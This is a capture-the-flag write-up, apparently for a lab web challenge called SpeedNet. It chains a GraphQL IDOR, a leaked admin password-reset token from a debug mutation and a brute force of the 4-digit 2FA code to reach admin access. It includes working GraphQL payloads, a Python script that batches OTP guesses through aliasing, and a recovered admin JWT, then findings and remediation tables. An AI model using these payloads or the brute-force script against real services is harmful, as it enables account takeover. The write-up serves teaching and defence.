
# Attack Chain

```
└─► Account registration → authenticated session (userId 2)
	 └─► GraphQL endpoint /graphql + introspection enabled → full schema exposed
		  └─► IDOR on userProfile(userId) → admin profile disclosed (userId 1, email)
			   └─► devForgotPassword(email) → admin password reset token leaked
				    └─► /reset-password?token= → admin password reset
					     └─► login(admin) → 2FA OTP challenge (4-digit, no rate limit)
						      └─► verifyTwoFactor OTP brute force (GraphQL batching) → admin JWT recovered
							       └─► updateProfile(twoFactorAuthEnabled:false) → 2FA disabled
								        └─► login(admin) without OTP → admin access
									         └─► Billing tab → flag
```

# Table of Contents

- [Enumeration](#enumeration)
- [GraphQL Enumeration](#graphql-enumeration)
    - [GraphQL IDOR](#graphql-idor)
- [Admin Password Reset](#admin-password-reset)
- [2FA Bypass](#2fa-bypass)
- [Disabling 2FA and Gaining Admin Access](#disabling-2fa-and-gaining-admin-access)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

> Speednet is an ISP platform. Join our bug bounty to find vulnerabilities and retrieve the hidden flag. Test using the email service at `http://IP:PORT/emails/` with address `test@email.htb`.

# Enumeration

The target was an ISP company website that let visitors register an account.

![SpeedNet - default](Images/SpeedNet%20-%20default.png)

A test webmail was exposed at `/emails/`, used to receive messages sent to `test@email.htb`.

![SpeedNet - mail](Images/SpeedNet%20-%20mail.png)

After registering, a welcome email landed in the test mailbox, and the profile page offered an optional 2FA feature.

![SpeedNet - register](Images/SpeedNet%20-%20register.png)

Proxying the traffic through Burp showed that the application talked to a GraphQL API at `/graphql`, both when creating the user and when toggling 2FA.

# GraphQL Enumeration

The profile was fetched through a `userProfile` query taking an integer `userId`. Our own account was `userId 2`.

```json
{"query":"\n    query GetUserProfile($userId: Int!) {\n      userProfile(userId: $userId) {\n        id\n        email\n        firstName\n        lastName\n        address\n        phoneNumber\n        twoFactorAuthEnabled\n      }\n    }\n  ","variables":{"userId":2}}
```

![SpeedNet - user profile](Images/SpeedNet%20-%20user%20profile.png)

Account details, including the 2FA state, were updated through an `updateProfile` mutation.

```json
{"query":"\n    mutation UpdateProfile($input: ProfileInput!) {\n      updateProfile(input: $input) {\n        firstName\n        lastName\n        address\n        phoneNumber\n        twoFactorAuthEnabled\n      }\n    }\n  ","variables":{"input":{"firstName":"a","lastName":"b","phoneNumber":"1","address":"a","twoFactorAuthEnabled":true}}}
```

![SpeedNet - update profile](Images/SpeedNet%20-%20update%20profile.png)

Introspection was enabled, which exposed the full schema and made the rest of the enumeration straightforward.

## GraphQL IDOR

The `userProfile` query did not check that the requested `userId` belonged to the caller. Replaying it with `userId 1` returned the administrator's profile (`admin@speednet.htb`), which had 2FA enabled.

```json
{"query":"\n    query GetUserProfile($userId: Int!) {\n      userProfile(userId: $userId) {\n        id\n        email\n        firstName\n        lastName\n        address\n        phoneNumber\n        twoFactorAuthEnabled\n      }\n    }\n  ","variables":{"userId":1}}
```

![SpeedNet - IDOR](Images/SpeedNet%20-%20IDOR.png)

The natural next idea was to flip the admin's `twoFactorAuthEnabled` the same way, but the `updateProfile` mutation carried no user identifier. Introspecting `ProfileInput` confirmed it had no `id` field, so the mutation only ever acted on the authenticated user, and the IDOR could not be reused here.

```json
{"query":"{ __type(name: \"ProfileInput\") { inputFields { name type { name kind ofType { name } } } } }"}
```

# Admin Password Reset

Introspecting the mutation type exposed the full set of mutations, including a debug one sitting next to the regular password reset.

```json
{"query":"{ __schema { mutationType { fields { name args { name type { name kind ofType { name } } } } } } }"}
```

```json
{"name":"forgotPassword","args":[{"name":"email","type":{"name":null,"kind":"NON_NULL","ofType":{"name":"String"}}}]},
{"name":"devForgotPassword","args":[{"name":"email","type":{"name":null,"kind":"NON_NULL","ofType":{"name":"String"}}}]},
```

The standard `forgotPassword` only returned a generic message, keeping the reset token on the server side.

```json
{"query":"mutation($email: String!) { forgotPassword(email: $email) }","variables":{"email":"admin@speednet.htb"}}
```

```json
{"data":{"forgotPassword":"Password reset instructions have been sent to your email"}}
```

The debug `devForgotPassword` leaked the reset token directly in its response, with no proof of mailbox ownership.

```json
{"query":"mutation($email: String!) { devForgotPassword(email: $email) }","variables":{"email":"admin@speednet.htb"}}
```

```json
{"data":{"devForgotPassword":"Dev only! Password reset token: 59766e80-a3b7-42a8-bf14-b7b576523bde"}}
```

Exercising the reset feature on our own account revealed the reset endpoint format.

```
/reset-password?token=<token>
```

Using the leaked token on that endpoint set a new password for the admin account. The admin account was then owned, but login was still gated behind 2FA.

![SpeedNet - admin 2FA](Images/SpeedNet%20-%20admin%202FA.png)

# 2FA Bypass

To understand the mechanism, 2FA was enabled on our own account and a login was triggered. The code arrived in the test mailbox.

```
Your SpeedNet ISP authentication code is: 8910 This code will expire in 5 minutes. If you did not request this code, please change your password immediately.
```

This gave the OTP characteristics:

- 4 digits
- 5 minutes validity
- no rate limit

The code was verified through a `verifyTwoFactor` mutation. Submitting a random OTP during the admin login flow returned the pending 2FA `token` to brute force against.

```json
{"query":"\n    mutation VerifyTwoFactor($token: String!, $otp: String!) {\n      verifyTwoFactor(token: $token, otp: $otp) {\n        token\n        user {\n          id\n          email\n          firstName\n          lastName\n          address\n          phoneNumber\n          twoFactorAuthEnabled\n        }\n      }\n    }\n  ","variables":{"token":"214f7290-3d73-4931-9804-5ea086f3423f","otp":"1234"}}
```

With only 10,000 possible codes and no rate limit, the whole keyspace was brute-forceable inside the 5-minute window. GraphQL aliasing was used to pack many `verifyTwoFactor` operations into a single HTTP request, so a handful of requests covered `0000` to `9999`. The winning operation returned a valid admin JWT.

```python
import requests
import re
from time import sleep

url = "http://speednet.htb/graphql"
jwt_pattern = r'[A-Za-z0-9\-_+=]+\.[A-Za-z0-9\-_+=]+\.[A-Za-z0-9\-_+=]+'

def generateRequest(two_factor_token, start_otp, end_otp):
    template = "mutation {"
    for otp in range(start_otp, end_otp + 1):
        template += f'a{str(otp)}: verifyTwoFactor(token: "{two_factor_token}", otp: "{str(otp)}")'
        template += '{token}'
    template += "}"
    return template

def sendRequest(template):
    header = {
        "Content-Type": "application/json"
    }
    payload = {
        "query": template
    }
    r = requests.post(url, headers=header, json=payload)
    if r.status_code == 429:
        return sendRequest(template)
    match = re.search(jwt_pattern, r.text)
    print(match)
    if match:
        print("JWT token:", match.group(0))
    else:
        print(f"Error: Failed")
    # print(r.status_code, r.text)

two_factor_token = "214f7290-3d73-4931-9804-5ea086f3423f"  # Replace with the reset password token
current = 0
while current in range(0, 10000):
    print(f"Trying OTP {current} to {current+100}")
    sendRequest(generateRequest(two_factor_token, current, current+100))
    current += 100
    sleep(1)
```

```
Trying OTP 7900 to 8000
<re.Match object; span=(14144, 14287), match='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQi>
JWT token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEsImlhdCI6MTc5ODY3NDYzNiwiZXhwIjoxNzk4Njc4MjM2fQ.x_Urr9ubxpX-uPizT32XGv3rmPknhL0ohPI-y5ZV2O0
```

Decoding the JWT confirmed `userId: 1`, i.e. the administrator session.

> The OTP is compared as a string, so codes should be zero-padded to 4 digits to cover leading-zero values. Replacing `str(otp)` with `f"{otp:04d}"` makes the script robust against codes such as `0042`. The admin code here fell in the `7900` range, so the unpadded version still hit it.

# Disabling 2FA and Gaining Admin Access

With the admin JWT set as the `Authorization` header, the `updateProfile` mutation was called to turn 2FA off.

```
POST /graphql HTTP/1.1
Host: 154.57.*.*:33029
Content-Type: application/json
Authorization: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEsImlhdCI6MTc5ODY3NDYzNiwiZXhwIjoxNzk4Njc4MjM2fQ.x_Urr9ubxpX-uPizT32XGv3rmPknhL0ohPI-y5ZV2O0

{"query":"\n    mutation UpdateProfile($input: ProfileInput!) {\n      updateProfile(input: $input) {\n        firstName\n        lastName\n        address\n        phoneNumber\n        twoFactorAuthEnabled\n      }\n    }\n  ","variables":{"input":{"firstName":"a","lastName":"b","phoneNumber":"1","address":"a","twoFactorAuthEnabled":false}}}
```

With 2FA disabled, a normal login as the admin no longer required an OTP and granted full access.

![SpeedNet - admin login success](Images/SpeedNet%20-%20admin%20login%20success.png)

The flag was located in the Billing tab.

> [!TIP]
> **Challenge Completed**


# Findings

|Finding|Severity|Impact|Remediation|
|---|---|---|---|
|`devForgotPassword` debug mutation returns the password reset token in its response|Critical|Full account takeover of any user, including admin, with only their email|Remove debug mutations from production builds|
|IDOR on `userProfile(userId)`|High|Any user's profile and PII readable by changing an integer|Enforce object-level authorization on the caller's identity|
|4-digit OTP with no rate limit, valid 5 min|High|2FA brute-forceable, defeating the MFA control|Rate-limit and lock OTP attempts; use longer codes|
|GraphQL introspection enabled in production|Low|Full schema and hidden fields exposed to attackers|Disable introspection outside development|

# Remediation

|Vulnerability|Recommendation|
|---|---|
|Debug password reset mutation|Strip `devForgotPassword` and any `dev`-only resolver from the production schema; never return reset tokens in API responses|
|Broken object-level authorization|Derive the target user from the authenticated session/token, not from a client-supplied `userId`; reject mismatches|
|Weak 2FA|Enforce per-token attempt limits and short lockouts on `verifyTwoFactor`; increase OTP length and bind it tightly to a single login session|
|Introspection exposure|Disable GraphQL introspection and query batching in production, or restrict them to authenticated internal use|

# Cleanup

|Action|Detail|
|---|---|
|Test account|Remove the registered `test@email.htb` account created for enumeration|
|Admin password|Admin password was reset during exploitation; restore or force a controlled reset|
|Admin 2FA|2FA was disabled on the admin account; re-enable it|

<div align="center">
  <img src="Images/SpeedNet%20-%20pwned.png" width="600" alt="SpeedNet has been Pwned">
</div>
